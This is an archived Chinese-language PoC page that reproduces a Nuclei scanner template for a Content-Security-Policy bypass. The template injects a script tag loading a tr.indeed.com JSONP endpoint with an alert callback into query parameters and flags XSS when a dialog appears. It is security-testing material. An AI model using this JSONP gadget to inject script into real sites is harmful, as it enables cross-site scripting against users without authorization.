---
title: 'indeed-tr-csp-bypass: Content-Security-Policy Bypass - Indeed TR'
cve: ''
severity: 中危
type: ''
vendor: ''
product: indeed-tr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/indeed-tr-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/Oaf-sirAyv3VWzmU5AZckwhzVJHwLnrSrvEv-W5SMaf3scjOCsar46n9vcFqvCwX3VXxcT-sGGGjPyPNS1BGhTtD1ltLWUZlvfgz1WPTCI39Ug
references:
- https://s4e.io/tools/indeed-tr-content-security-policy-bypass-scanner
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://outpost24.com/blog/content-security-policy-guide/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# indeed-tr-csp-bypass: Content-Security-Policy Bypass - Indeed TR

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Oaf-sirAyv3VWzmU5AZckwhzVJHwLnrSrvEv-W5SMaf3scjOCsar46n9vcFqvCwX3VXxcT-sGGGjPyPNS1BGhTtD1ltLWUZlvfgz1WPTCI39Ug) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：indeed-tr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: indeed-tr-csp-bypass

info:
  name: Content-Security-Policy Bypass - Indeed TR
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,indeed-tr,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "indeed.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: indeed_tr_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://tr.indeed.com/m/newjobs?q=&l=&ts=1734358724474&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "indeed_tr_csp_xss == true"
# digest: 4a0a00473045022100e90eb7d5defb8528b8745c75b8c7b8c76293b86b66b3081c76538f9e3b10b3f6022008de5be8f59beb2e3a4f5ef079a88155f9732a23fd9968889943776038c5d99d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_indeed-tr-csp-bypass-content-security-policy-bypass-indeed-tr.yaml`](../../pocs/2025/2025_indeed-tr-csp-bypass-content-security-policy-bypass-indeed-tr.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/indeed-tr-csp-bypass.yaml
- https://s4e.io/tools/indeed-tr-content-security-policy-bypass-scanner
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://outpost24.com/blog/content-security-policy-guide/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
